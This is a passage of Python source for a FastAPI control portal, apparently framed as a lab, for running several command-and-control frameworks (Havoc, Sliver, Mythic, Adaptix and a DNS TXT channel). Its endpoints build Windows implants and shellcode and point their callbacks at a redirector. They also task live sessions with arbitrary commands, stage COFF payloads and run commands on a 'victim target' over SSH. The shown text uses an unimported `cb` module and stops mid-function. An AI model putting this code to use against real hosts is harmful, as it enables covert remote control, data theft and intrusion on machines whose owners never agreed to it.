"""C2Stack Flight Control & Visual Learning Hub API Server.

Serves the interactive dashboard, manages Docker services, verifies OPSEC redirector
routing, dissects DNS TXT covert channels, and provides cross-framework payload stagers.
"""

from __future__ import annotations

import base64
import hmac
import http.client
import ipaddress
import json
import os
import re
import socket
import subprocess
from concurrent.futures import ThreadPoolExecutor
from concurrent.futures import TimeoutError as FuturesTimeoutError
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

from fastapi import Depends, FastAPI, HTTPException, Query, Request
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import FileResponse, HTMLResponse, JSONResponse, Response
from fastapi.staticfiles import StaticFiles
from pydantic import BaseModel, Field


def verify_operator_auth(request: Request) -> None:
    """Require the operator key remotely; allow keyless loopback-only labs."""
    api_key = os.environ.get("C2STACK_API_KEY") or os.environ.get("PORTAL_API_KEY")
    if not api_key:
        peer = request.client.host if request.client else ""
        try:
            loopback = ipaddress.ip_address(peer).is_loopback
        except ValueError:
            loopback = False
        if loopback:
            return
        raise HTTPException(
            status_code=401,
            detail="Operator API key required for non-loopback portal access",
        )
    token = request.headers.get("X-API-Key")
    if not token:
        auth_hdr = request.headers.get("Authorization", "")
        if auth_hdr.startswith("Bearer "):
            token = auth_hdr[7:].strip()
    if not token or not hmac.compare_digest(token, api_key):
        raise HTTPException(
            status_code=401,
            detail=(
                "Unauthorized: invalid or missing operator API key "
                "(provide X-API-Key or Authorization: Bearer <key>)"
            ),
        )


APP_VERSION = "3.2.0"

app = FastAPI(
    title="C2Stack Flight Control",
    version=APP_VERSION,
    description="Unified Management & Visual Learning Portal for C2Stack",
)


@app.middleware("http")
async def authenticate_api_requests(request: Request, call_next):
    """Apply one authentication policy to every API read and control route."""
    if request.url.path == "/api" or request.url.path.startswith("/api/"):
        try:
            verify_operator_auth(request)
        except HTTPException as exc:
            return JSONResponse(
                {"detail": exc.detail}, status_code=exc.status_code, headers=exc.headers
            )
    return await call_next(request)


@app.middleware("http")
async def set_browser_security_headers(request: Request, call_next):
    response = await call_next(request)
    response.headers.setdefault("X-Content-Type-Options", "nosniff")
    response.headers.setdefault("Referrer-Policy", "no-referrer")
    response.headers.setdefault("X-Frame-Options", "DENY")
    response.headers.setdefault(
        "Permissions-Policy",
        "camera=(), microphone=(), geolocation=(), payment=()",
    )
    if request.url.path == "/":
        response.headers.setdefault(
            "Content-Security-Policy",
            "default-src 'self'; base-uri 'self'; object-src 'none'; "
            "frame-ancestors 'none'; form-action 'self'; script-src 'self'; "
            "style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; "
            "img-src 'self' data: blob:; "
            "font-src 'self' data: https://fonts.gstatic.com; connect-src 'self'",
        )
    return response

app.add_middleware(
    CORSMiddleware,
    # The dashboard is served from this same origin, so no cross-origin access
    # is needed. A wildcard origin combined with allow_credentials is invalid
    # per the CORS spec and, if it ever were honoured, would let any page on
    # the host drive the container-control endpoints (start/stop/restart).
    allow_origins=[],
    allow_credentials=False,
    allow_methods=["GET"],
    allow_headers=["Content-Type"],
)

STATIC_DIR = Path(__file__).resolve().parent / "static"
if STATIC_DIR.exists():
    app.mount("/static", StaticFiles(directory=str(STATIC_DIR)), name="static")

# Lab settings resolve through labconfig (UI override > env > default); see
# labconfig.py. Reading them through accessors - not module constants - is
# what makes the values changeable from the UI without restarting anything.
import drift  # noqa: E402
import labconfig  # noqa: E402

REDIRECTOR_HOST = os.environ.get("REDIRECTOR_HOST", "127.0.0.1")


def _cfg(key: str) -> str:
    return labconfig.get(key)


def _cfg_int(key: str, fallback: int) -> int:
    return labconfig.get_int(key, fallback)


def _prefix(framework: str) -> str:
    return _cfg(f"{framework}_uri_prefix")


def _victim_ip() -> str:
    """Victim-facing address implants call back to."""
    return _cfg("victim_redirector_ip")


def _header_pair() -> tuple[str, str]:
    return _cfg("c2_header_name"), _cfg("c2_header_value")


def _prefixes() -> dict[str, str]:
    return {fw: _cfg(f"{fw}_uri_prefix") for fw in
            ("meridian", "sliver", "havoc", "adaptix", "mythic")}


def _ports() -> dict[str, dict[str, Any]]:
    http = f"via redirector :{_cfg_int('redirector_http_port', 80)}"
    return {
        "redirector": {"http": _cfg_int("redirector_http_port", 80),
                       "internal": 80, "type": "Edge Proxy / Decoy"},
        "meridian": {"dns": _cfg_int("meridian_dns_port", 15353), "http": http,
                     "type": "HTTP / DNS TXT C2"},
        "sliver": {"control": _cfg_int("sliver_ctrl_port", 31337),
                   "http": http, "type": "Go C2 / In-Memory .NET"},
        "havoc": {"teamserver": _cfg_int("havoc_ts_port", 40056),
                  "http": http, "type": "C++ Demon / EDR Evasion"},
        "adaptix": {"teamserver": _cfg_int("adaptix_ts_port", 4321),
                    "http": http, "type": "Go Multiplayer C2"},
        "mythic": {"ui": _cfg_int("mythic_ui_port", 7443), "http": http,
                   "type": "Extensible Web C2"},
    }


def _victim_base() -> str:
    """http://<victim-ip>:<redirector-port> - the base every stager builds on."""
    return f"http://{_victim_ip()}:{_cfg_int('redirector_http_port', 80)}"


# Legacy aliases kept for the existing call sites below; they are resolved
# per access through the module __getattr__ hook at the bottom of this block
# so a settings change is visible immediately everywhere.
MERIDIAN_DNS_PORT = int(os.environ.get("MERIDIAN_DNS_PORT", "15353"))


def __getattr__(name: str) -> Any:
    """Resolve the historic module-level settings names dynamically.

    External importers (tests, tools) that still do `app.VICTIM_REDIRECTOR_IP`
    keep working, and always see the current configured value rather than
    whatever the environment said at import.
    """
    if name == "VICTIM_REDIRECTOR_IP":
        return _victim_ip()
    if name == "REDIRECTOR_PORT":
        return _cfg_int("redirector_http_port", 80)
    if name == "C2_HEADER_NAME":
        return _cfg("c2_header_name")
    if name == "C2_HEADER_VALUE":
        return _cfg("c2_header_value")
    if name == "MERIDIAN_DNS_DOMAIN":
        return _cfg("meridian_dns_domain")
    if name == "FRAMEWORK_PREFIXES":
        return _prefixes()
    raise AttributeError(f"module {__name__!r} has no attribute {name!r}")


# ============================================================================
# Docker Integration (Socket inside container, CLI fallback on host)
# ============================================================================

class UnixSocketHTTPConnection(http.client.HTTPConnection):
    """HTTP connection over a local Unix domain socket."""

    def __init__(self, socket_path: str, timeout: int = 5) -> None:
        super().__init__("localhost", timeout=timeout)
        self.socket_path = socket_path

    def connect(self) -> None:
        self.sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        self.sock.settimeout(self.timeout)
        self.sock.connect(self.socket_path)


def query_docker_socket(path: str, method: str = "GET", body: dict[str, Any] | None = None) -> Any:
    """Send an HTTP request directly to Docker's unix socket."""
    sock_path = "/var/run/docker.sock"
    if not os.path.exists(sock_path):
        return None

    conn = UnixSocketHTTPConnection(sock_path, timeout=4)
    try:
        headers = {"Host": "localhost"}
        payload_data = None
        if body is not None:
            headers["Content-Type"] = "application/json"
            payload_data = json.dumps(body)

        conn.request(method, path, body=payload_data, headers=headers)
        response = conn.getresponse()
        raw = response.read().decode("utf-8", errors="replace")
        if response.status in (200, 201, 204):
            return json.loads(raw) if raw.strip().startswith(("{", "[")) else raw
        return None
    except Exception:
        return None
    finally:
        # Always close: previously an exception between connect() and close()
        # leaked the fd until GC (fine on CPython, a real leak elsewhere).
        try:
            conn.close()
        except Exception:
            pass


def get_docker_containers() -> list[dict[str, Any]]:
    """Retrieve running/stopped containers via unix socket or docker CLI fallback."""
    # 1. Try Docker socket (when running inside container)
    socket_res = query_docker_socket("/containers/json?all=1")
    if socket_res and isinstance(socket_res, list):
        return socket_res

    # 2. Try Docker CLI (when running on host e.g. Windows/macOS/Linux host shell)
    import subprocess
    try:
        proc = subprocess.run(
            ["docker", "ps", "--all", "--format", "{{json .}}"],
            capture_output=True,
            text=True,
            timeout=3,
        )
        if proc.returncode == 0 and proc.stdout.strip():
            cli_containers = []
            for line in proc.stdout.strip().splitlines():
                if not line.strip():
                    continue
                try:
                    c = json.loads(line)
                    name = c.get("Names", "").strip()
                    cli_containers.append({
                        "Id": c.get("ID", ""),
                        "Names": [f"/{name}"] if name and not name.startswith("/") else [name],
                        "State": c.get("State", "unknown").lower(),
                        "Status": c.get("Status", ""),
                        "Image": c.get("Image", ""),
                        "Ports": c.get("Ports", ""),
                    })
                except Exception:
                    continue
            return cli_containers
    except Exception:
        pass

    return []


def run_container_lifecycle(container_id: str, action: str) -> bool:
    """Execute lifecycle action via unix socket or docker CLI fallback."""
    if action not in ("start", "stop", "restart"):
        return False

    res = query_docker_socket(f"/containers/{container_id}/{action}", method="POST")
    if res is not None:
        return True

    import subprocess
    try:
        proc = subprocess.run(
            ["docker", action, container_id], capture_output=True, text=True, timeout=10
        )
        return proc.returncode == 0
    except Exception:
        return False


def get_container_logs(container_id: str, tail: int = 100) -> str:
    """Fetch logs from container via unix socket or docker CLI fallback."""
    logs_raw = query_docker_socket(f"/containers/{container_id}/logs?stdout=1&stderr=1&tail={tail}")
    if logs_raw:
        return str(logs_raw)

    import subprocess
    try:
        proc = subprocess.run(
            ["docker", "logs", "--tail", str(tail), container_id],
            capture_output=True, text=True, timeout=5,
        )
        out = (proc.stdout or "") + (proc.stderr or "")
        return out if out.strip() else "No recent logs."
    except Exception as e:
        return f"Error reading logs: {e}"


def probe_tcp_port(host: str, port: int, timeout: float = 0.5) -> bool:
    """Test TCP port availability."""
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def probe_dns_txt_port(host: str, port: int, domain: str, timeout: float = 1.0) -> bool:
    """UDP liveness probe for the Meridian DNS listener.

    Meridian's only published port is UDP (DNS TXT C2), so a TCP connect probe
    always fails and reported the service as down while it was serving. Send a
    `ping.<domain>` TXT query and accept any well-formed answer (QR set, RCODE 0).
    """
    def _encode_name(name: str) -> bytes:
        out = b""
        for label in name.split("."):
            out += bytes([len(label)]) + label.encode("ascii")
        return out + b"\x00"

    header = b"\x12\x34\x01\x00\x00\x01" + b"\x00\x00" * 3
    question = header + _encode_name(domain) + b"\x00\x10\x00\x01"  # QTYPE=TXT, QCLASS=IN
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
            sock.settimeout(timeout)
            sock.sendto(question, (host, port))
            data, _ = sock.recvfrom(4096)
    except OSError:
        return False
    return len(data) > 12 and bool(data[2] & 0x80) and (data[3] & 0x0F) == 0


def resolve_host_probe_address() -> str:
    """Published ports live on the Docker host, not in this container's
    namespace. Resolve the host gateway from the default route (falling back
    to loopback) so health probes hit the right interface."""
    try:
        import struct

        with open("/proc/net/route") as f:  # noqa: SIM115
            for line in f.read().splitlines()[1:]:
                parts = line.split()
                if len(parts) >= 3 and parts[1] == "00000000":
                    return socket.inet_ntoa(struct.pack("<I", int(parts[2], 16)))
    except Exception:
        pass
    return "127.0.0.1"


PROBE_HOST = os.environ.get("PROBE_HOST") or resolve_host_probe_address()


# ============================================================================
# Models
# ============================================================================

class RedirectorTestRequest(BaseModel):
    url_path: str = Field(default="/gateway/v1/telemetry", description="Request URI path")
    headers: dict[str, str] = Field(default_factory=dict, description="HTTP Request Headers")
    method: str = Field(default="GET", description="HTTP Method")


class VictimCommandRequest(BaseModel):
    command: str = Field(..., description="Command to run on the victim target over SSH")
    timeout: int = Field(30, description="Seconds before ssh gives up")


class AdaptixListenerRequest(BaseModel):
    name: str = Field("cadre_http", description="Listener instance name")
    # Optional fields fall back to the live lab settings at call time, so a
    # UI change is picked up without the client having to resend them.
    callback_address: str | None = Field(
        None, description="Where the AGENT dials (the redirector). "
                          "Default: <victim IP>:<redirector port>")
    uri: str | None = Field(None, description="Must match ADAPTIX_URI_PREFIX")
    port: int | None = Field(None, description="In-container bind port")
    c2_header: str | None = Field(None, description="Redirector gate header name")
    c2_header_value: str | None = Field(None, description="Gate header value")


class AdaptixAgentRequest(BaseModel):
    agent: str = Field("beacon")
    listener: str = Field("cadre_http", description="Listener INSTANCE name")
    arch: str = Field("x64")
    format: str = Field("Exe")
    sleep: str = Field("30s")
    jitter: int = Field(0, description="Must be 0 on this snapshot (PR #379 bug)")


class AdaptixTaskRequest(BaseModel):
    agent_id: str = Field(..., description="a_id from /api/ops/adaptix/agents")
    cmdline: str = Field(..., description="Raw Adaptix command, e.g. 'whoami'")


class HavocBuildRequest(BaseModel):
    arch: str = Field("x64", description="x64 | x86")
    format: str = Field("Windows Exe",
                        description="Windows Exe | Windows Dll | Windows Shellcode | "
                                    "Windows Service Exe")
    listener: str = Field("c2stack - http", description="Listener instance name")
    sleep: int = Field(5, description="Beacon sleep in seconds")
    jitter: int = Field(15, description="0-100")


@app.get("/api/ops/havoc/sessions")
def ops_havoc_sessions() -> dict[str, Any]:
    """Live Havoc Demon sessions via the raw WebSocket protocol."""
    import havoc_client as hv
    try:
        return {"ok": True, "sessions": hv._run(hv.HavocClient().list_sessions())}
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


@app.get("/api/ops/havoc/listeners")
def ops_havoc_listeners() -> dict[str, Any]:
    import havoc_client as hv
    try:
        r = hv._run(hv.HavocClient().login_and_scan())
        return {"ok": True, "authenticated": r["authenticated"],
                "listeners": r["listeners"]}
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


@app.post("/api/ops/havoc/build", dependencies=[Depends(verify_operator_auth)])
def ops_havoc_build(req: HavocBuildRequest) -> dict[str, Any]:
    """Build a Demon payload server-side. No Qt client involved.

    Returns the PE base64-encoded plus the team's build console so failures
    (e.g. a missing cross-compiler) are visible rather than a bare error.
    """
    import havoc_client as hv
    try:
        cfg = hv.demon_config(sleep=req.sleep, jitter=req.jitter)
        result = hv._run(hv.HavocClient().build_payload(
            listener=req.listener, arch=req.arch, fmt=req.format, config=cfg))
        return {
            "ok": True,
            "filename": result["filename"],
            "size": result["size"],
            "base64": base64.b64encode(result["payload"]).decode("ascii"),
            "console": result["console"],
        }
    except hv.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


class HavocTaskRequest(BaseModel):
    demon_id: str = Field(..., description="Demon session ID")
    command: str = Field(..., description="Console command to execute")
    wait: int = Field(25, description="Seconds to wait for Demon beacon output")


@app.post("/api/ops/havoc/task", dependencies=[Depends(verify_operator_auth)])
def ops_havoc_task_post(req: HavocTaskRequest) -> dict[str, Any]:
    """Task a Havoc session directly via POST."""
    import havoc_client as hv
    try:
        return {"ok": True, "result": hv._run(
            hv.HavocClient().task(req.demon_id, req.command, wait=float(req.wait)))}
    except (cb.BackendError, hv.BackendError, OSError) as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


@app.get("/api/ops/havoc/task", deprecated=True, dependencies=[Depends(verify_operator_auth)])
def ops_havoc_task(demon_id: str, command: str,
                   wait: int = 25) -> dict[str, Any]:
    """Reject the retired mutating GET; tasking is POST-only."""
    raise HTTPException(
        status_code=405,
        detail="GET tasking has been removed; use POST /api/ops/havoc/task",
        headers={"Allow": "POST"},
    )


class SliverGenerateRequest(BaseModel):
    kind: str = Field("session", description="beacon | session (sessions are "
                                             "taskable immediately; beacons need "
                                             "`interactive` first)")
    c2_url: str | None = Field(
        None, description="Implant callback URL. Default: "
                          "<victim IP>:<redirector port><sliver prefix>")
    target_os: str = Field("windows", description="windows | linux")
    arch: str = Field("amd64", description="amd64 | 386")


@app.get("/api/ops/sliver/beacons")
def ops_sliver_beacons() -> dict[str, Any]:
    """Checked-in Sliver beacons (read-only: beacons take no direct tasks)."""
    import sliver_client as sc
    try:
        return {"ok": True, "beacons": sc.beacons()}
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


@app.get("/api/ops/sliver/tasks")
def ops_sliver_tasks(beacon_id: str) -> dict[str, Any]:
    """Beacon task states (queued/sent/completed) for async beacon tasking."""
    import sliver_client as sc
    try:
        return {"ok": True, "tasks": sc.beacon_tasks(beacon_id)}
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


@app.get("/api/ops/meridian/events")
def ops_meridian_events(
    limit: int = Query(default=100, ge=1, le=500),
    since: str | None = Query(default=None, max_length=64),
) -> dict[str, Any]:
    """Bounded live Meridian DNS frame events (read-only events.jsonl tail)."""
    try:
        return cb.meridian_events(limit=limit, since=since)
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


class MythicUploadResponse(BaseModel):
    agent_file_id: str
    filename: str


class MythicBuildRequest(BaseModel):
    output_type: str = Field("WinExe", description="WinExe | Shellcode | Service | Source")
    shellcode_format: str = Field("Binary", description="Donut format for Shellcode")
    shellcode_bypass: str = Field("Continue on fail")
    debug: bool = Field(False)
    adjust_filename: bool = Field(True)
    enable_keying: bool = Field(False)
    keying_method: str = Field("Hostname", description="Hostname | Domain | Registry")
    keying_value: str = Field(
        "", description="Upper-cased at build; Domain compares NETBIOS UserDomainName"
    )
    registry_path: str = Field("")
    registry_value: str = Field("")
    registry_comparison: str = Field("Matches", description="Matches | Contains")
    filename: str = Field("apollo-portal.exe")
    # NOTE: Registry keying is broken upstream (CS1009 on any real path);
    # the endpoint passes values through and reports the build error plainly.


def _mythic_http_c2() -> dict[str, Any]:
    """Working http-profile C2 shape (bare host + full-path post_uri).

    A rooted post_uri REPLACES any base path (HttpProfile.cs ParseURLAndPort),
    so a path-carrying host + "data" silently phones http://host/data into the
    decoy. callback_host carries no port (OPSEC rejects it).
    """
    return {
        "callback_host": f"http://{_victim_ip()}",
        "callback_port": _cfg_int('redirector_http_port', 80),
        "callback_interval": 10,
        "callback_jitter": 23,
        "headers": {_cfg('c2_header_name'): _cfg('c2_header_value')},
        "post_uri": f"{_prefixes()['mythic']}/data",
        "AESPSK": "aes256_hmac",
        "encrypted_exchange_check": True,
        "killdate": "2027-09-07",
        "proxy_host": "",
        "proxy_port": "",
        "proxy_user": "",
        "proxy_pass": "",
    }


@app.post("/api/ops/mythic/build", dependencies=[Depends(verify_operator_auth)])
def ops_mythic_build(req: MythicBuildRequest) -> dict[str, Any]:
    """Submit an Apollo build. Returns immediately with the payload uuid.

    dotnet builds take minutes and would block the single uvicorn worker, so
    submission is sync but the BUILD is async server-side: poll
    GET /api/ops/mythic/build/{uuid} for phase, then fetch the binary from
    GET /api/ops/mythic/payload/{uuid}.
    """
    client = cb.MythicClient()
    params = {
        "output_type": req.output_type,
        "shellcode_format": req.shellcode_format,
        "shellcode_bypass": req.shellcode_bypass,
        "adjust_filename": req.adjust_filename,
        "debug": req.debug,
        "enable_keying": req.enable_keying,
        "keying_method": req.keying_method,
        "keying_value": req.keying_value,
        "registry_path": req.registry_path,
        "registry_value": req.registry_value,
        "registry_comparison": req.registry_comparison,
    }
    definition = {
        "payload_type": "apollo",
        "selected_os": "Windows",
        "filename": req.filename,
        "description": f"portal build {req.output_type}",
        "build_parameters": [{"name": k, "value": v} for k, v in params.items()],
        "c2_profiles": [{"c2_profile": "http",
                         "c2_profile_parameters": _mythic_http_c2()}],
        # Loader commands included so COFF flows work out of the box.
        "commands": ["shell", "whoami", "ls", "ps", "download", "upload",
                     "execute_coff", "register_coff", "register_file",
                     "powershell", "run", "sleep", "exit"],
    }
    try:
        out = client.post(
            "/api/v1.4/createpayload_webhook",
            {"input": {"payloadDefinition": json.dumps(definition)}})
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc
    # Webhook replies arrive as CONCATENATED json objects ({...}{...});
    # find the success chunk carrying the uuid.
    uuid = ""
    for chunk in json.dumps(out).split("}{"):
        try:
            obj = json.loads(chunk if chunk.startswith("{") else "{" + chunk)
            if isinstance(obj, dict) and obj.get("uuid"):
                uuid = obj["uuid"]
        except ValueError:
            continue
    if not uuid:
        raise HTTPException(status_code=502,
                            detail=f"build not queued: {json.dumps(out)[:300]}")
    return {"ok": True, "uuid": uuid,
            "status_url": f"/api/ops/mythic/build/{uuid}"}


@app.get("/api/ops/mythic/build/{uuid}")
def ops_mythic_build_status(uuid: str) -> dict[str, Any]:
    """Build phase for a submitted Apollo payload."""
    import re as _re
    # mythic_psql does no parameter binding: whitelist the uuid shape so a
    # path parameter can never become SQL.
    if not _re.fullmatch(r"[0-9a-fA-F-]{36}", uuid or ""):
        raise HTTPException(status_code=400, detail="malformed payload uuid")
    try:
        rows = cb.mythic_psql(
            "SELECT build_phase, left(build_message, 500), "
            f"left(build_stderr, 500) FROM payload WHERE uuid='{uuid}';",
            ["phase", "message", "stderr"])
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc
    if not rows:
        raise HTTPException(status_code=404, detail="unknown payload uuid")
    r = rows[0]
    out: dict[str, Any] = {"ok": True, "uuid": uuid, "phase": r.get("phase"),
                           "message": (r.get("message") or "")[:500]}
    if r.get("phase") == "error":
        out["stderr"] = (r.get("stderr") or "")[-800:]
    if r.get("phase") == "success":
        out["download_url"] = f"/api/ops/mythic/payload/{uuid}"
    return out


@app.get("/api/ops/mythic/payload/{uuid}")
def ops_mythic_payload(uuid: str):
    """Download a built Apollo payload through the portal (JWT stays inside)."""
    import re as _re

    from fastapi.responses import Response as FastAPIResponse
    if not _re.fullmatch(r"[0-9a-fA-F-]{36}", uuid or ""):
        raise HTTPException(status_code=400, detail="malformed payload uuid")
    client = cb.MythicClient()
    try:
        data = client.get(f"/direct/download/{uuid}", timeout=300)
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc
    return FastAPIResponse(
        content=data, media_type="application/octet-stream",
        headers={"Content-Disposition": f'attachment; filename="apollo-{uuid}.bin"'})


@app.post("/api/ops/mythic/upload", dependencies=[Depends(verify_operator_auth)])
async def ops_mythic_upload(request: Request) -> dict[str, Any]:
    """Stage an operator file (e.g. a COFF .o) in Mythic for tasking.

    Multipart form with a `file` field (same contract as
    task_upload_file_webhook — JSON bodies are rejected with "Missing file
    in form"). Returns the agent_file_id to reference from register_file /
    execute_coff "Use Existing File" flows.
    """
    form = await request.form()
    upload = form.get("file")
    if upload is None or not hasattr(upload, "read"):
        raise HTTPException(status_code=400,
                            detail="multipart form with a `file` field required")
    content = await upload.read()
    filename = getattr(upload, "filename", None) or "upload.bin"
    import urllib.request as _url
    import uuid as _uuid
    boundary = "----x" + _uuid.uuid4().hex
    CRLF = "\r\n"
    body = ((f"--{boundary}{CRLF}Content-Disposition: form-data; "
             f'name="file"; filename="{filename}"{CRLF}'
             f"Content-Type: application/octet-stream{CRLF}{CRLF}").encode()
            + content + CRLF.encode()
            + (f"--{boundary}--{CRLF}").encode())
    client = cb.MythicClient()
    token = client._login()
    req = _url.Request(
        f"{client.endpoint}/api/v1.4/task_upload_file_webhook", data=body,
        headers={"Authorization": f"Bearer {token}",
                 "Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST")
    try:
        with _url.urlopen(req, timeout=120) as resp:
            data = json.loads(resp.read().decode("utf-8", "replace"))
    except Exception as exc:
        raise HTTPException(status_code=502, detail=str(exc)[:200]) from exc
    if data.get("status") == "error":
        raise HTTPException(status_code=502, detail=str(data.get("error"))[:200])
    return {"ok": True, "agent_file_id": data.get("agent_file_id"),
            "filename": filename, "size": len(content)}


@app.post("/api/ops/sliver/generate", dependencies=[Depends(verify_operator_auth)])
def ops_sliver_generate(req: SliverGenerateRequest) -> dict[str, Any]:
    """Build a Sliver implant server-side (garble compile, ~40s+).

    The 48 MB binary stays in the sliver container; the response carries the
    `docker cp` retrieval command instead of a giant base64 body.
    """
    import sliver_client as sc
    # Fall back to the live lab settings so the UI only has to send overrides.
    c2_url = req.c2_url or (f"{_victim_ip()}:"
                            f"{_cfg_int('redirector_http_port', 80)}"
                            f"{_prefix('sliver')}")
    try:
        return {"ok": True, **sc.generate(req.kind, c2_url,
                                          req.target_os, req.arch)}
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


@app.get("/api/ops/catalogues")
def ops_catalogues() -> dict[str, Any]:
    """Tasking vocabularies per framework, for the Operations Console.

    Each catalogue entry is source-derived (Havoc: ConsoleInput.cc +
    CommandSend.cc + teamserver demons.go; Adaptix: beacon_agent
    ax_config.axs; Meridian: implant mtasks; Sliver: implant CLI help).
    Entries carry per-command live-verification state in
    Doc/internal/CAPABILITY-MATRIX.md - the catalogue itself asserts shapes,
    not results.
    """
    import adaptix_client as ax
    import havoc_client as hv
    return {
        "havoc": {
            name: {"help": spec["help"], "verified": bool(spec.get("verified"))}
            for name, spec in hv.COMMANDS.items()
        },
        "adaptix": {
            name: {"help": spec["help"], "example": spec["example"]}
            for name, spec in ax.COMMANDS.items()
        },
        "meridian": {
            "exec": {"help": "Run without shell (argv split): exec <cmd...>"},
            "shell": {"help": "Run via /bin/sh -c (Linux) — Windows implants "
                              "lack a shell; prefer exec with cmd.exe"},
            "download": {"help": "Retrieve file: download <remote path>"},
            "upload": {"help": "Send file: upload <local> <remote>"},
            "sleep": {"help": "Beacon profile: sleep <sec> [jitter%]"},
            "exit": {"help": "Ask the implant to exit cleanly"},
        },
        "sliver": {
            "execute": {"help": "Run binary directly (NO shell): "
                                "program [args...]; wrap shell work in "
                                "cmd.exe \"/c ...\""},
            "getuid": {"help": "Session user/SID"},
            "hostname": {"help": "Target hostname (via execute)"},
            "download": {"help": "Fetch file: download <remote> <local>"},
            "upload": {"help": "Send file: upload <local> <remote>"},
            "ps": {"help": "Remote process list"},
            "info": {"help": "Session info"},
        },
        "mythic": {
            "shell": {"help": "ALIAS: params is the RAW command line, not JSON"},
            "powershell": {"help": "Named command (JSON args)"},
            "ls/cd/pwd/cat/download/upload": {"help": "Named FS commands (JSON args)"},
            "execute_coff": {"help": "COFF loader (verified live): upload the "
                             ".o via POST /api/ops/mythic/upload (multipart "
                             "`file` field), register_file it by filename, "
                             "then execute_coff {coff_name, function_name, "
                             "timeout}. Beacon imports need __declspec("
                             "dllimport) or the loader returns status 1"},
            "register_coff/register_file": {"help": "Stage .o files by name "
                                            "(Use Existing File group)"},
        },
    }


class DnsDissectRequest(BaseModel):
    payload_text: str = Field(
        default="whoami /all",
        description="Command or message to transmit over DNS TXT",
    )
    domain_suffix: str = Field(default="c2.lab.local", description="DNS C2 zone suffix")
    session_id: str = Field(default="A3F99B", description="Hex or Base32 session identifier")


# ============================================================================
# Routes
# ============================================================================

@app.get("/", response_class=HTMLResponse)
async def serve_index() -> Any:
    """Serve the single page application dashboard."""
    index_path = STATIC_DIR / "index.html"
    if index_path.exists():
        return FileResponse(str(index_path))
    return HTMLResponse("<h1>C2Stack Portal Dashboard</h1><p>Static index.html not found.</p>")


def _find_service_container(
    docker_containers: list[dict[str, Any]],
    service_name: str,
    project_name: str | None = None,
) -> dict[str, Any] | None:
    """Identify container by Compose service/project labels and canonical names.

    Prevents cross-project collisions where similarly named containers or
    substring matches (e.g. 'other-project-sliver-1') would otherwise be selected.
    """
    target_svc = service_name.lower()
    # Public status/action routes call the service `mythic`; Docker Compose
    # names its server container `mythic_server`.
    compose_service = {"mythic": "mythic_server"}.get(target_svc, target_svc)
    project_env = (project_name or os.environ.get("COMPOSE_PROJECT_NAME") or "c2stack").lower()

    # Compose labels are authoritative only when both identity labels agree.
    owned = []
    for c in docker_containers:
        labels = c.get("Labels") or {}
        lbl_svc = str(labels.get("com.docker.compose.service", "")).lower()
        lbl_prj = str(labels.get("com.docker.compose.project", "")).lower()
        if lbl_svc == compose_service and lbl_prj == project_env:
            owned.append(c)
    if len(owned) == 1:
        return owned[0]
    if len(owned) > 1:
        return None

    # Some older Docker-compatible runtimes omit labels. Accept only the
    # canonical full Compose name for this project/service and a numeric index.
    service_pattern = re.escape(compose_service).replace("_", "[-_]")
    canonical = re.compile(
        rf"^{re.escape(project_env)}[-_]{service_pattern}[-_]\d+$", re.IGNORECASE
    )
    named = []
    for c in docker_containers:
        labels = c.get("Labels") or {}
        label_project = str(labels.get("com.docker.compose.project", "")).lower()
        label_service = str(labels.get("com.docker.compose.service", "")).lower()
        if (label_project and label_project != project_env) or (
            label_service and label_service != compose_service
        ):
            continue
        for raw_name in c.get("Names", []):
            name = raw_name.lstrip("/").lower()
            if canonical.fullmatch(name):
                named.append(c)
                break
    return named[0] if len(named) == 1 else None


@app.get("/api/status")
def get_status() -> dict[str, Any]:
    """Return health, published ports, and container states across the stack."""
    docker_containers = get_docker_containers()
    services_status = {}
    for svc, meta in _ports().items():
        matched_container = None
        target_c = _find_service_container(docker_containers, svc)
        if target_c:
            matched_container = {
                "id": str(target_c.get("Id", ""))[:12],
                "state": target_c.get("State", "unknown").lower(),
                "status": target_c.get("Status", ""),
            }
        # Check port reachability (published host ports only; string values
        # like "via redirector :80" describe internal bindings and are skipped)
        is_port_live = False
        port_key = next(
            (k for k in ("control", "teamserver", "ui", "dns", "http")
             if isinstance(meta.get(k), int)),
            None,
        )
        if port_key == "dns":
            # UDP-only published port: probe it as DNS, not as TCP
            is_port_live = probe_dns_txt_port(PROBE_HOST, meta["dns"], _cfg('meridian_dns_domain'))
        elif port_key is not None:
            is_port_live = probe_tcp_port(PROBE_HOST, meta[port_key])

        # State evaluation: running if docker says running OR if port is responding
        is_running = False
        if matched_container and matched_container["state"] == "running":
            is_running = True
        elif is_port_live:
            is_running = True

        state = (
            "running" if is_running
            else (matched_container["state"] if matched_container else "stopped")
        )

        services_status[svc] = {
            "name": svc.capitalize(),
            "role": meta["type"],
            "state": state,
            "ports": meta,
            "container": matched_container,
            "port_live": is_port_live,
            "uri_prefix": _prefixes().get(svc),
        }

    return {
        "version": APP_VERSION,
        "timestamp": datetime.now(UTC).isoformat(),
        "docker_available": bool(docker_containers),
        "redirector_http_port": _cfg_int('redirector_http_port', 80),
        "victim_redirector_ip": _victim_ip(),
        "c2_header": f"{_cfg('c2_header_name')}: {_cfg('c2_header_value')}",
        "services": services_status,
    }


@app.post("/api/containers/{service_name}/action", dependencies=[Depends(verify_operator_auth)])
def container_action(service_name: str, action: str) -> dict[str, Any]:
